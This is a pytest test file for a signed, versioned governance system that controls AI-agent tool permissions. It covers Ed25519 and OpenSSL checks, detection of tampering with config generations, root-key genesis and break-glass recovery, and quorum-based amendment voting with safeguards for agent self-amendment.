"""The constitution: office.toml, generations, amendments, the root of trust (README "Constitution and generations",
SPEC 3.8, invariants 21-24). Network-free; the openssl cross-check runs only when the CLI is present."""
import copy
import json
import os
import shutil
import subprocess
import tomllib
from pathlib import Path

import pytest

from conftest import Clock

ROOT = Path(__file__).resolve().parent.parent
DEPLOY = ROOT / "deploy"
CKEY, GKEY = b"c" * 32, b"g" * 32
ROOT_SK = bytes(range(32))


# ---- helpers ----------------------------------------------------------------------------------------------------- #
def root_pub():
    from constitution import ed25519
    return ed25519.public_key(ROOT_SK)


def example_doc():
    from constitution import ed25519
    doc = tomllib.loads((DEPLOY / "office.example.toml").read_text())
    doc["constitution"]["root_key"] = ed25519.key_id(root_pub())
    return doc


def five_member_doc():
    """The example with a five-member assembly (majority 3, two thirds 4) and two sovereign members."""
    doc = example_doc()
    for i in ("m4", "m5"):
        doc["identities"].append({"id": i, "kind": "human", "tags": []})
    court = next(c for c in doc["courts"] if c["name"] == "assembly")
    court["bench"] = ["principal", "cfo", "general-counsel", "m4", "m5"]
    return doc


class Office:
    """One test office: a source dir with office.toml, a generations dir, a gate DB and a Constitution."""

    def __init__(self, tmp_path, doc=None, clock=None):
        from constitution.amend import Constitution
        from constitution.gens import Generations
        from gate.store import Store
        self.tmp = tmp_path
        self.src = tmp_path / "src"
        (self.src / "briefs").mkdir(parents=True)
        (self.src / "briefs" / "researcher.md").write_text("# researcher\n")
        self.gdir = tmp_path / "gens"
        self.gdir.mkdir()
        self.clock = clock or Clock()
        self.gens = Generations(self.gdir, CKEY, root_pub(), clock=self.clock)
        self.store = Store(tmp_path / "gate.db")
        self.ran, self.notes = [], []
        self.c = Constitution(self.store, self.gens, lambda: GKEY, clock=self.clock, notify=self.notes.append,
                              runner=lambda argv: self.ran.append(argv) or {"exit": 0})
        self.doc = copy.deepcopy(doc if doc is not None else example_doc())

    def build(self, doc=None):
        from constitution.tomlw import dumps
        (self.src / "office.toml").write_text(dumps(doc if doc is not None else self.doc))
        return self.gens.build(self.src / "office.toml")

    def genesis(self):
        from constitution import ed25519
        from constitution.gens import genesis_statement
        g = self.build()
        assert g.n == 0
        self.gens.attach_root(0, ed25519.sign(ROOT_SK, genesis_statement(g.hash)))
        return self.c.switch(0, genesis=True, by="registry")

    def amend(self, doc, voters, side="aye"):
        g = self.build(doc)
        a = self.c.propose(g.n, "principal")
        for v in voters:
            a = self.c.vote(a["amendment_id"], v, side, a["to_hash"])
        return g, a


def widened(doc):
    d = copy.deepcopy(doc)
    t = next(t for t in d["seats"]["researcher"]["tools"] if t["name"] == "send_message")
    t["mode"] = "allow"
    return d


# ---- the TOML writer and Ed25519 --------------------------------------------------------------------------------- #
def test_toml_writer_round_trips_awkward_values():
    from constitution.tomlw import dumps
    d = {"a": "x\\y\"z\n\t\x01\x7f é ✓", "b": 1, "c": 1.5, "d": 2.0, "e": True, "f": [1, "two", [3]],
         "g key": {"h.i": "j", "k": [{"l": 1}, {"m": {"n": []}}]}, "o": [], "p": {"q": {}},
         "r": r"^[a-z0-9._-]+@example\.org$", "s": {"t": {"u": 1}}, "v": [{"w": 1}, 2], "x": -1e300}
    text = dumps(d)
    assert tomllib.loads(text) == d
    assert dumps(tomllib.loads(text)) == text           # byte-stable


RFC8032 = [("9d61b19deffd5a60ba844af492ec2cc44449c5697b326919703bac031cae7f60",
            "d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a", "",
            "e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e065224901555fb8821590a33bacc61e39701cf9b46bd25bf5f0"
            "595bbe24655141438e7a100b"),
           ("4ccd089b28ff96da9db6c346ec114e0f5b8a319f35aba624da8cf6ed4fb8a6fb",
            "3d4017c3e843895a92b70aa74d1b7ebc9c982ccf2ec4968cc0cd55f12af4660c", "72",
            "92a009a9f0d4cab8720e820b5f642540a2b27b5416503f8fb3762223ebdb69da085ac1e43e15996e458f3613d0f11d8c387b2eaeb4"
            "302aeeb00d291612bb0c00")]


@pytest.mark.parametrize("sk,pk,msg,sig", RFC8032)
def test_ed25519_rfc8032_vectors(sk, pk, msg, sig):
    from constitution import ed25519
    sk, pk, msg, sig = (bytes.fromhex(x) for x in (sk, pk, msg, sig))
    assert ed25519.public_key(sk) == pk and ed25519.sign(sk, msg) == sig
    assert ed25519.verify(pk, msg, sig)
    assert not ed25519.verify(pk, msg + b"x", sig)
    bad = bytearray(sig)
    bad[5] ^= 1
    assert not ed25519.verify(pk, msg, bytes(bad))
    s = int.from_bytes(sig[32:], "little") + ed25519.L         # malleated S >= L: refused
    assert not ed25519.verify(pk, msg, sig[:32] + s.to_bytes(32, "little"))


@pytest.mark.skipif(shutil.which("openssl") is None, reason="no openssl CLI")
def test_ed25519_matches_openssl_both_ways(tmp_path):
    from constitution import ed25519
    key = tmp_path / "k.pem"
    subprocess.run(["openssl", "genpkey", "-algorithm", "ed25519", "-out", str(key)], check=True, timeout=30,
                   stdin=subprocess.DEVNULL, capture_output=True)
    pub = subprocess.run(["openssl", "pkey", "-in", str(key), "-pubout"], check=True, timeout=30,
                         stdin=subprocess.DEVNULL, capture_output=True).stdout
    msg = tmp_path / "m"
    msg.write_bytes(b'{"v":1,"action":"genesis"}')
    sig = subprocess.run(["openssl", "pkeyutl", "-sign", "-rawin", "-inkey", str(key), "-in", str(msg)],
                         check=True, timeout=30, stdin=subprocess.DEVNULL, capture_output=True).stdout
    sk, pk = ed25519.parse_private(key.read_bytes()), ed25519.parse_public(pub)
    assert ed25519.public_key(sk) == pk
    assert ed25519.verify(pk, msg.read_bytes(), ed25519.parse_signature(sig))
    assert ed25519.sign(sk, msg.read_bytes()) == sig                   # deterministic: the same bytes as OpenSSL
    ours = tmp_path / "ours.sig"
    ours.write_bytes(ed25519.sign(sk, msg.read_bytes()))
    pubf = tmp_path / "p.pem"
    pubf.write_text(ed25519.public_pem(pk))
    r = subprocess.run(["openssl", "pkeyutl", "-verify", "-rawin", "-pubin", "-inkey", str(pubf), "-in", str(msg),
                        "-sigfile", str(ours)], timeout=30, stdin=subprocess.DEVNULL, capture_output=True)
    assert r.returncode == 0


# ---- render ------------------------------------------------------------------------------------------------------ #
def test_render_round_trip_equals_the_example_configs():
    """Hand-written pieces -> office.toml -> render: every piece comes back equal (parsed)."""
    from constitution.model import from_pieces, render
    from constitution.tomlw import dumps
    pol = {"researcher": tomllib.loads((DEPLOY / "policies" / "researcher.toml").read_text())}
    bench = tomllib.loads((DEPLOY / "bench.example.toml").read_text())
    gw = json.loads((DEPLOY / "agentgateway" / "config.example.json").read_text())
    tk = tomllib.loads((ROOT / "tickets" / "example.toml").read_text())
    eng = {"researcher": {"requires": ["zdr"], "engines": [
        {"harness": "codex", "model": "gpt-6-sol", "auth": "sub:codex-main", "labels": ["zdr"]}]}}
    doc = tomllib.loads(dumps(from_pieces(policies=pol, bench=bench, gateway=gw, tickets=tk, engines=eng)))
    files = render(doc)
    assert set(files) == {"policies/researcher.toml", "bench.toml", "agentgateway.json", "tickets.toml",
                          "engines/researcher.toml"}
    assert tomllib.loads(files["policies/researcher.toml"].decode()) == pol["researcher"]
    assert tomllib.loads(files["bench.toml"].decode()) == bench
    assert json.loads(files["agentgateway.json"]) == gw
    assert tomllib.loads(files["tickets.toml"].decode()) == tk
    assert tomllib.loads(files["engines/researcher.toml"].decode()) == eng["researcher"]
    from gate.bench import Bench
    for prof in sorted((DEPLOY / "profiles").glob("*.toml")):          # every example bench round-trips too
        b = tomllib.loads(prof.read_text())
        if "seat" in b:                                                  # (a seat policy, not a bench)
            continue
        assert tomllib.loads(dumps(b)) == b
        Bench(tomllib.loads(dumps(b)))                                   # and still loads


def test_example_office_toml_renders_the_example_policy_and_gateway(tmp_path):
    from constitution.model import render
    from deploy.check_config import check
    from gate.bench import Bench
    from gate.policy import Policy
    files = render(example_doc(), base_dir=DEPLOY)
    rendered = Policy.from_bytes(files["policies/researcher.toml"])
    example = Policy.load(DEPLOY / "policies" / "researcher.toml")
    assert [(r.target, r.name, r.mode, r.strict_args) for r in rendered.tools] == \
        [(r.target, r.name, r.mode, r.strict_args) for r in example.tools]
    assert rendered.caps == example.caps and rendered.sponsor == example.sponsor
    gw = json.loads(files["agentgateway.json"])
    want = json.loads((DEPLOY / "agentgateway" / "config.example.json").read_text())
    assert gw == want                                        # same seats, so the same rendered rules
    bench = Bench(tomllib.loads(files["bench.toml"].decode()))
    assert check(gw, {"researcher": rendered}, bench) == []
    assert files["briefs/researcher.md"] == (DEPLOY / "briefs" / "researcher.md").read_bytes()
    # deterministic: the same office.toml gives the same bytes, so no policy version changes on a rebuild
    assert render(example_doc(), base_dir=DEPLOY) == files


@pytest.mark.parametrize("breakage,match", [
    (lambda d: d["seats"]["researcher"]["tools"].append({"target": "x", "name": "y", "mode": "maybe"}), "mode"),
    (lambda d: d["gateway"]["mcp"]["policies"].update(mcpAuthorization={"rules": []}), "rendered from the seats"),
    (lambda d: d["gateway"]["mcp"]["policies"]["jwtAuth"].update(mode="optional"), "strict"),
    (lambda d: d["courts"][0].update(jurisdiction=["pay.*"]), "no court with jurisdiction"),
    (lambda d: d["courts"][1].update(jurisdiction=["*"]), "class:amendment"),
    (lambda d: d["constitution"].update(agents_may_amend="ordinary"), "autonomy_acknowledged"),
    (lambda d: d["constitution"]["sovereign"].update(members=["registry"]), "must sit on the entrenched court"),
    (lambda d: d["constitution"].update(root_key="ed25519:xyz"), "root_key"),
    (lambda d: d.update(classes=[{"name": "amendment", "tools": ["a.b"]}]), "reserved"),
    (lambda d: d["seats"]["researcher"]["engines"].append(
        {"harness": "opencode", "model": "m", "auth": "sub:claude-x", "labels": ["zdr"]}), "engines"),
    (lambda d: d["seats"]["researcher"].update(brief="../outside.md"), "relative path"),
    (lambda d: d.update(stray=1), "unknown keys"),
])
def test_render_refuses_what_a_loader_refuses(breakage, match):
    from constitution.model import ModelError, render
    d = example_doc()
    breakage(d)
    with pytest.raises(ModelError, match=match):
        render(d, base_dir=DEPLOY)


def test_render_refuses_a_symlinked_brief(tmp_path):
    from constitution.model import ModelError, render
    (tmp_path / "briefs").mkdir()
    (tmp_path / "secret").write_text("x")
    os.symlink(tmp_path / "secret", tmp_path / "briefs" / "researcher.md")
    with pytest.raises(ModelError, match="researcher.md"):
        render(example_doc(), base_dir=tmp_path)


# ---- generations: build, manifest, tamper ------------------------------------------------------------------------ #
def test_build_is_immutable_and_signed(tmp_path):
    o = Office(tmp_path)
    g = o.build()
    assert g.n == 0 and (o.gdir / "0" / "manifest.json").exists()
    assert set(g.file_hashes) == {"office.toml", "policies/researcher.toml", "bench.toml", "agentgateway.json",
                                  "engines/researcher.toml", "tickets.toml", "briefs/researcher.md"}
    assert oct(os.stat(o.gdir / "0" / "policies" / "researcher.toml").st_mode & 0o777) == "0o444"
    assert oct(os.stat(o.gdir / "0").st_mode & 0o777) == "0o555"
    g1 = o.build()
    assert g1.n == 1 and g1.hash != g.hash
    assert g1.file_hashes == g.file_hashes                   # same source, same bytes: versions do not move
    assert not [p for p in o.gdir.iterdir() if p.name.startswith(".build")]


def _writable(p):
    os.chmod(p.parent, 0o755)
    os.chmod(p, 0o644) if p.exists() else None


@pytest.mark.parametrize("tamper,match", [
    (lambda d: (_writable(d / "policies" / "researcher.toml"),
                (d / "policies" / "researcher.toml").write_text('seat = "researcher"\nsponsor = "x"\n')),
     "does not match the manifest"),
    (lambda d: (_writable(d / "policies" / "evil.toml"), (d / "policies" / "evil.toml").write_text("x")),
     "file set differs"),
    (lambda d: (_writable(d / "bench.toml"), (d / "bench.toml").unlink(),
                os.symlink(d / "agentgateway.json", d / "bench.toml")), "not a regular file"),
    (lambda d: (_writable(d / "manifest.sig"), (d / "manifest.sig").write_text("0" * 64)), "signature"),
    (lambda d: (_writable(d / "manifest.json"),
                (d / "manifest.json").write_bytes((d / "manifest.json").read_bytes().replace(b'"v":1', b'"v":2'))),
     "signature"),
    (lambda d: (os.chmod(d, 0o755), (d / "extra").mkdir()), "unexpected directory"),
])
def test_manifest_tamper_detection(tmp_path, tamper, match):
    from constitution.gens import GenError
    o = Office(tmp_path)
    o.build()
    o.build()
    tamper(o.gdir / "1")
    with pytest.raises(GenError, match=match):
        o.gens.verify(1)


def test_a_renamed_generation_or_another_key_does_not_verify(tmp_path):
    from constitution.gens import Generations, GenError
    o = Office(tmp_path)
    o.build()
    o.build()
    os.rename(o.gdir / "1", o.gdir / "7")
    with pytest.raises(GenError, match="not this generation"):
        o.gens.verify(7)
    with pytest.raises(GenError, match="signature"):
        Generations(o.gdir, b"k" * 32, root_pub()).verify(7)


def test_symlink_tricks_in_generations(tmp_path):
    from constitution.gens import GenError
    o = Office(tmp_path)
    o.genesis()
    os.unlink(o.gdir / "current")
    os.symlink("../elsewhere", o.gdir / "current")
    with pytest.raises(GenError, match="bare generation number"):
        o.gens.current()
    os.unlink(o.gdir / "current")
    os.mkdir(o.gdir / "current")
    with pytest.raises(GenError, match="not a symlink"):
        o.gens.current()
    os.rmdir(o.gdir / "current")
    other = tmp_path / "planted"
    shutil.copytree(o.gdir / "0", other)
    os.symlink(other, o.gdir / "5")                          # a generation that is a symlink is not a generation
    assert 5 not in o.gens.numbers()
    with pytest.raises(GenError):
        o.gens.verify(5)


# ---- the root of trust ------------------------------------------------------------------------------------------- #
def test_generation_zero_needs_the_pinned_root_signature(tmp_path):
    from constitution import ed25519
    from constitution.gens import GenError, genesis_statement
    o = Office(tmp_path)
    g = o.build()
    with pytest.raises(GenError, match="no root signature"):
        o.gens.verify(0)
    with pytest.raises(GenError, match="no root signature"):
        o.c.switch(0, genesis=True)
    other = bytes([7]) * 32
    with pytest.raises(GenError, match="does not verify"):
        o.gens.attach_root(0, ed25519.sign(other, genesis_statement(g.hash)))
    with pytest.raises(GenError, match="does not verify"):          # the right key, but another statement
        o.gens.attach_root(0, ed25519.sign(ROOT_SK, genesis_statement("0" * 64)))
    o.gens.attach_root(0, ed25519.sign(ROOT_SK, genesis_statement(g.hash)))
    assert o.gens.verify(0).hash == g.hash
    with pytest.raises(GenError, match="already"):
        o.gens.attach_root(0, ed25519.sign(ROOT_SK, genesis_statement(g.hash)))
    out = o.c.switch(0, genesis=True, by="registry")
    assert out["how"] == "genesis" and o.gens.current() == 0


def test_generation_zero_must_declare_the_pinned_root_key(tmp_path):
    from constitution import ed25519
    from constitution.gens import GenError
    d = example_doc()
    d["constitution"]["root_key"] = ed25519.key_id(ed25519.public_key(b"\x09" * 32))
    o = Office(tmp_path, d)
    with pytest.raises(GenError, match="pinned root key"):
        o.build()


def test_no_second_genesis_and_break_glass_recovers(tmp_path, capsys):
    from constitution import ed25519
    from constitution.amend import AmendError
    o = Office(tmp_path)
    o.genesis()
    os.unlink(o.gdir / "current")                    # someone removed `current`
    with pytest.raises(AmendError, match="never a second genesis"):
        o.c.switch(0, genesis=True)
    st = o.c.break_glass_statement(0)
    out = o.c.switch(0, statement=st, root_sig=ed25519.sign(ROOT_SK, st), by="registry")
    assert out["how"] == "break-glass" and o.gens.current() == 0
    assert "BREAK-GLASS" in out["reason"]


# ---- the diff and its classifier ---------------------------------------------------------------------------------- #
def classify_docs(a, b):
    from constitution.diff import classify
    return classify(a, b)


def test_diff_ordinary_change_and_widening():
    base = example_doc()
    changes, cls = classify_docs(base, widened(base))
    assert not cls.entrenched
    assert cls.affected_seats == ["researcher"]
    assert any("chat.send_message ask -> allow (widens)" in s for s in cls.lines)
    assert "researcher" in cls.widened
    d = copy.deepcopy(base)
    d["seats"]["researcher"]["tools"][1]["mode"] = "gate"     # ask and gate are the same thing: no change
    assert classify_docs(base, d)[0] == []


@pytest.mark.parametrize("edit,path", [
    (lambda d: d["identities"].append({"id": "newp", "kind": "human", "tags": ["role:principal"]}),
     "sovereignty.principals"),
    (lambda d: d["identities"][2].update(tags=["role:sysadmin"]), "sovereignty.principals"),
    (lambda d: d["constitution"].update(ordinary_quorum=1), "constitution.ordinary_quorum"),
    (lambda d: d["constitution"]["sovereign"].update(members=["principal"]), "constitution.sovereign.members"),
    (lambda d: d["courts"][1].update(quorum=1), "courts.assembly.quorum"),
    (lambda d: d["seats"]["researcher"]["caps"][0].update(count_max=99), "seats.researcher.caps.chat-rate.count_max"),
    (lambda d: d["gateway"]["config"].update(adminAddr="127.0.0.1:15001"), "gateway.config.adminAddr"),
    (lambda d: d.update(autonomy_acknowledged="no human review; I accept the consequences"),
     "autonomy_acknowledged"),
])
def test_diff_entrenched_changes(edit, path):
    base = example_doc()
    d = copy.deepcopy(base)
    edit(d)
    _, cls = classify_docs(base, d)
    assert cls.entrenched, cls.to_dict()
    assert any(p == path or p.startswith(path + ".") for p in cls.entrenched_changes), cls.entrenched_changes


def test_diff_catches_an_indirect_change_to_who_amends():
    """An amendment court that selects by tag: tagging a new identity puts it on the court. Only the resolved
    membership shows that; the [[courts]] text does not change."""
    base = example_doc()
    base["courts"][1]["bench"] = ["principal", "cfo", "justice:pay"]
    d = copy.deepcopy(base)
    d["identities"].append({"id": "new-finance", "kind": "human", "tags": ["justice:pay"]})
    _, cls = classify_docs(base, d)
    assert cls.entrenched
    assert any(p.startswith("sovereignty.courts") for p in cls.entrenched_changes)


# ---- amendments --------------------------------------------------------------------------------------------------- #
def test_amendment_binds_to_the_manifest_hash_and_is_used_once(tmp_path):
    from constitution.amend import AmendError
    o = Office(tmp_path)
    o.genesis()
    g = o.build(widened(o.doc))
    a = o.c.propose(g.n, "principal", "let the researcher post without asking")
    assert a["kind"] == "ordinary" and a["court"] == "assembly" and a["quorum"] == 2
    with pytest.raises(AmendError, match="exact manifest hash"):
        o.c.vote(a["amendment_id"], "cfo", "aye", "0" * 64)
    with pytest.raises(AmendError, match="host CLI"):
        o.c.vote(a["amendment_id"], "cfo", "aye", a["to_hash"], via="seat")
    with pytest.raises(AmendError, match="not a binding member"):
        o.c.vote(a["amendment_id"], "registry", "aye", a["to_hash"])
    with pytest.raises(AmendError, match="not granted"):
        o.c.switch(g.n, amendment_id=a["amendment_id"])
    o.c.vote(a["amendment_id"], "cfo", "aye", a["to_hash"])
    with pytest.raises(AmendError, match="already voted"):
        o.c.vote(a["amendment_id"], "cfo", "aye", a["to_hash"])
    a = o.c.vote(a["amendment_id"], "general-counsel", "aye", a["to_hash"])
    assert a["status"] == "granted"
    other = o.build(widened(o.doc))                         # same content, another generation: another hash
    with pytest.raises(AmendError, match="another generation"):
        o.c.switch(other.n, amendment_id=a["amendment_id"])
    out = o.c.switch(g.n, amendment_id=a["amendment_id"], by="registry")
    assert o.gens.current() == g.n and out["how"] == "amendment"
    with pytest.raises(AmendError, match="enacted|already"):               # replaying the ruling
        o.c.switch(g.n, amendment_id=a["amendment_id"])
    rows = [r for r in o.store.audit() if r["tool"] == "generation.switch"]
    assert [r["actor"] for r in rows] == ["root", "constitution"] and rows[1]["case_id"] == a["amendment_id"]


def test_a_ruling_is_stale_once_another_generation_is_in_force(tmp_path):
    """TOCTOU between ruling and switch: two amendments granted against generation 0; enacting one makes the other
    stale, so it cannot be used against the generation the court never saw."""
    from constitution.amend import AmendError
    o = Office(tmp_path)
    o.genesis()
    g1, a1 = o.amend(widened(o.doc), ["cfo", "general-counsel"])
    d2 = copy.deepcopy(o.doc)
    d2["seats"]["researcher"]["approval_ttl_s"] = 60
    g2, a2 = o.amend(d2, ["cfo", "general-counsel"])
    assert a1["status"] == a2["status"] == "granted"
    o.c.switch(g1.n, amendment_id=a1["amendment_id"])
    with pytest.raises(AmendError, match="stale"):
        o.c.switch(g2.n, amendment_id=a2["amendment_id"])
    assert o.c.show(a2["amendment_id"])["status"] == "stale"
    with pytest.raises(AmendError, match="stale"):
        o.c.vote(a2["amendment_id"], "principal", "aye", a2["to_hash"])


def test_a_target_tampered_after_the_ruling_is_refused(tmp_path):
    from constitution.gens import GenError
    o = Office(tmp_path)
    o.genesis()
    g, a = o.amend(widened(o.doc), ["cfo", "general-counsel"])
    p = o.gdir / str(g.n) / "policies" / "researcher.toml"
    _writable(p)
    p.write_text(p.read_text().replace('mode = "allow"', 'mode = "allow"', 1) + "\n")
    with pytest.raises(GenError, match="does not match"):
        o.c.switch(g.n, amendment_id=a["amendment_id"])
    assert o.gens.current() == 0


def test_refusal_expiry_and_no_bench(tmp_path):
    o = Office(tmp_path)
    o.genesis()
    g, a = o.amend(widened(o.doc), ["cfo", "general-counsel"], side="nay")
    assert a["status"] == "refused"
    g2 = o.build(widened(o.doc))
    a2 = o.c.propose(g2.n, "principal")
    o.clock.advance(8 * 86400)
    assert o.c.show(a2["amendment_id"])["status"] == "open"
    assert [x["status"] for x in o.c.amendments() if x["amendment_id"] == a2["amendment_id"]] == ["expired"]


def test_switch_is_atomic(tmp_path, monkeypatch):
    """A failure before the flip leaves everything as it was: the ruling unspent, no switch on record, current
    unchanged."""
    o = Office(tmp_path)
    o.genesis()
    g, a = o.amend(widened(o.doc), ["cfo", "general-counsel"])

    def boom(n):
        raise OSError("disk full")
    monkeypatch.setattr(o.gens, "flip", boom)
    with pytest.raises(OSError):
        o.c.switch(g.n, amendment_id=a["amendment_id"])
    assert o.gens.current() == 0
    assert o.c.show(a["amendment_id"])["status"] == "granted"
    assert len(o.c.history()) == 1
    monkeypatch.undo()
    o.c.switch(g.n, amendment_id=a["amendment_id"])
    assert o.gens.current() == g.n and len(o.c.history()) == 2
    assert not [p for p in o.gdir.iterdir() if p.name.startswith(".current")]


def test_rollback_is_an_amendment_unless_break_glass(tmp_path):
    from constitution import ed25519
    from constitution.amend import AmendError
    o = Office(tmp_path)
    o.genesis()
    g, a = o.amend(widened(o.doc), ["cfo", "general-counsel"])
    o.c.switch(g.n, amendment_id=a["amendment_id"])
    assert o.c.previous() == 0
    with pytest.raises(AmendError, match="exactly one of"):
        o.c.switch(0)
    r = o.c.propose(o.c.previous(), "principal", "roll back")
    for v in ("cfo", "general-counsel"):
        r = o.c.vote(r["amendment_id"], v, "aye", r["to_hash"])
    o.c.switch(0, amendment_id=r["amendment_id"])
    assert o.gens.current() == 0 and o.c.previous() == g.n
    st = o.c.break_glass_statement(g.n)                      # and forward again, by the root key alone
    o.c.switch(g.n, statement=st, root_sig=ed25519.sign(ROOT_SK, st))
    assert o.gens.current() == g.n


def test_rollback_to_a_weaker_constitution_is_entrenched(tmp_path):
    """A generation with a weaker constitution stays weaker: going back to it is an entrenched amendment, judged by
    the stronger constitution in force."""
    o = Office(tmp_path, five_member_doc())
    weak = copy.deepcopy(o.doc)
    weak["constitution"]["entrenched_quorum"] = "majority"
    o.build(weak)                                            # generation 0: the weaker constitution
    from constitution import ed25519
    from constitution.gens import genesis_statement
    o.gens.attach_root(0, ed25519.sign(ROOT_SK, genesis_statement(o.gens.verify(0, require_root=False).hash)))
    o.c.switch(0, genesis=True)
    g, a = o.amend(o.doc, ["principal", "cfo", "general-counsel"])        # strengthen: entrenched, majority of 5
    assert a["kind"] == "entrenched" and a["quorum"] == 3 and a["status"] == "granted"
    o.c.switch(g.n, amendment_id=a["amendment_id"])
    r = o.c.propose(o.c.previous(), "principal", "back to the old rules")
    assert r["kind"] == "entrenched" and r["quorum"] == 4                 # the 2/3 in force now decides
    for v in ("principal", "cfo", "general-counsel"):
        r = o.c.vote(r["amendment_id"], v, "aye", r["to_hash"])
    assert r["status"] == "open"


def test_sovereign_change_needs_the_entrenched_quorum_and_the_sovereign(tmp_path):
    o = Office(tmp_path, five_member_doc())
    o.doc["constitution"]["sovereign"]["quorum"] = 2
    o.genesis()
    d = copy.deepcopy(o.doc)
    d["constitution"]["sovereign"] = {"members": ["principal", "cfo", "m4"], "quorum": 2}
    g = o.build(d)
    a = o.c.propose(g.n, "principal")
    assert a["kind"] == "entrenched" and a["quorum"] == 4 and a["sovereign_quorum"] == 2
    assert a["sovereign"] == ["principal", "cfo"]
    for v in ("general-counsel", "m4", "m5"):               # three ayes: a majority, short of 2/3
        a = o.c.vote(a["amendment_id"], v, "aye", a["to_hash"])
    assert a["status"] == "open"
    a = o.c.vote(a["amendment_id"], "principal", "aye", a["to_hash"])
    assert a["status"] == "open"                            # four ayes, but only one of the two sovereign ayes
    a = o.c.vote(a["amendment_id"], "cfo", "nay", a["to_hash"])
    assert a["status"] == "refused"                         # the sovereign quorum can no longer be reached
    # the same change as an ordinary amendment does not exist: the classifier decides, not the proposer
    o2 = Office(tmp_path / "two", five_member_doc())
    o2.genesis()
    g2 = o2.build(widened(o2.doc))
    b = o2.c.propose(g2.n, "principal")
    assert b["kind"] == "ordinary" and b["quorum"] == 3 and b["sovereign_quorum"] == 0


def autonomous_doc(ack=True, agents="all"):
    from gate.bench import AUTONOMY_ACK
    doc = example_doc()
    doc["identities"] += [{"id": f"judge-{x}", "kind": "agent", "tags": ["justice:*"]} for x in "abc"]
    doc["courts"][1].update(bench=["justice:*"], binding="any")
    doc["courts"][0]["bench"] = ["justice:*"]
    doc["courts"][0]["binding"] = "any"
    doc["constitution"]["agents_may_amend"] = agents
    doc["constitution"]["sovereign"] = {"members": ["judge-a", "judge-b"], "quorum": 1}
    for x in "abc":                                         # an agent identity's id is its seat
        doc["seats"][f"judge-{x}"] = {"sponsor": "ops@example.org", "tools": []}
    if ack:
        doc["autonomy_acknowledged"] = AUTONOMY_ACK
        doc["constitution"]["autonomy_acknowledged"] = AUTONOMY_ACK
    return doc


def test_autonomous_profile_amends_itself_only_with_acknowledgement(tmp_path):
    from constitution.amend import AmendError
    from constitution.model import ModelError, render
    with pytest.raises(ModelError, match="autonomy_acknowledged"):
        render(autonomous_doc(ack=False), base_dir=DEPLOY)
    o = Office(tmp_path, autonomous_doc())
    o.genesis()
    d = copy.deepcopy(o.doc)
    d["constitution"]["ordinary_quorum"] = 3                     # entrenched; agents may amend everything here
    g = o.build(d)
    a = o.c.propose(g.n, "principal")
    assert a["kind"] == "entrenched" and set(a["members"]) == {"judge-a", "judge-b", "judge-c"}
    with pytest.raises(AmendError, match="own seat"):
        o.c.vote(a["amendment_id"], "judge-a", "aye", a["to_hash"])            # agents vote through their seat
    for v in ("judge-a", "judge-b"):
        a = o.c.vote(a["amendment_id"], v, "aye", a["to_hash"], via="seat")
    assert a["status"] == "granted"
    out = o.c.switch(g.n, amendment_id=a["amendment_id"])
    assert "autonomous: no human vote" in out["reason"]
    assert [r["autonomous"] for r in o.store.audit() if r["tool"] == "generation.switch"][-1] == 1


def test_an_agent_never_sits_on_an_amendment_to_its_own_seat(tmp_path):
    o = Office(tmp_path, autonomous_doc())
    o.genesis()
    d = copy.deepcopy(o.doc)
    d["seats"]["judge-a"]["tools"] = [{"target": "host", "name": "shell", "mode": "allow"}]
    g = o.build(d)
    a = o.c.propose(g.n, "principal")
    assert a["excluded"] == ["judge-a"] and "judge-a" not in a["members"]
    assert a["diff"]["widened"]["judge-a"] == ["host.shell added as allow"]


def test_agents_only_advise_on_entrenched_clauses_unless_all(tmp_path):
    o = Office(tmp_path, autonomous_doc(agents="ordinary"))
    o.doc["constitution"]["sovereign"] = {"members": ["principal"], "quorum": 1}
    o.doc["courts"][1]["bench"] = ["justice:*", "principal"]
    o.genesis()
    d = copy.deepcopy(o.doc)
    d["constitution"]["ttl_s"] = 3600
    a = o.c.propose(o.build(d).n, "principal")
    assert a["kind"] == "entrenched" and a["members"] == ["principal"]
    assert sorted(a["advisory"]) == ["judge-a", "judge-b", "judge-c"]
    o.c.vote(a["amendment_id"], "judge-a", "aye", a["to_hash"], via="seat")       # an opinion, not a vote
    assert o.c.show(a["amendment_id"])["opinions"][0]["advisory"] is True
    a = o.c.vote(a["amendment_id"], "principal", "aye", a["to_hash"])
    assert a["status"] == "granted"


# ---- what a switch does to the gate ------------------------------------------------------------------------------- #
def test_switch_voids_grants_of_changed_seats_only(tmp_path):
    o = Office(tmp_path)
    o.doc["seats"]["other"] = {"sponsor": "bob@example.org", "tools": [
        {"target": "chat", "name": "send_message", "mode": "ask"}]}
    o.genesis()
    g0 = o.gens.verify(0)
    v_r, v_o = g0.file_hashes["policies/researcher.toml"], g0.file_hashes["policies/other.toml"]
    with o.store.transaction() as conn:
        for aid, actor, v in (("a1", "researcher", v_r), ("a2", "other", v_o)):
            conn.execute("INSERT INTO approvals (approval_id, request_hash, policy_version, actor, subject, target, "
                         "tool, arguments_json, status, created_at, expires_at) VALUES (?,?,?,?,?,?,?,?,?,?,?)",
                         (aid, aid, v, actor, "s", "chat", "send_message", "{}", "approved", 0, 1e12))
        conn.execute("INSERT INTO warrants (warrant_id, grantor, grantee, body_json, body_hash, sig, issued_at, "
                     "status) VALUES ('w1','principal','researcher',?,'h','s',0,'live')",
                     (json.dumps({"policy_version": v_r}),))
        conn.execute("INSERT INTO lifts (lift_id, case_id, actor, request_hash, policy_version, body_json, sig, "
                     "created_at, status) VALUES ('l1','c','researcher','h',?,'{}','s',0,'live')", (v_r,))
    g, a = o.amend(widened(o.doc), ["cfo", "general-counsel"])
    out = o.c.switch(g.n, amendment_id=a["amendment_id"])
    assert out["voided"] == {"researcher": 3}
    st = {r["approval_id"]: r["status"] for r in o.store.approvals()}
    assert st == {"a1": "void", "a2": "approved"}
    assert o.store.rows("warrants")[0]["status"] == "revoked"
    assert o.store.rows("lifts")[0]["status"] == "withdrawn"


def test_the_gate_reads_the_generation_in_force(tmp_path):
    from gate.bench import FileBench
    from gate.core import CallRequest, Gate
    from gate.policy import DirPolicySource
    o = Office(tmp_path)
    o.genesis()
    kf = tmp_path / "gate.key"
    kf.write_bytes(GKEY)
    os.chmod(kf, 0o600)
    gate = Gate(DirPolicySource(o.gdir / "current" / "policies"), o.store, clock=o.clock,
                bench=FileBench(o.gdir / "current" / "bench.toml", kf))
    req = CallRequest("researcher", None, "chat", "send_message", {"channel": "#lab", "text": "hi"})
    assert gate.decide(req).verdict == "pending"
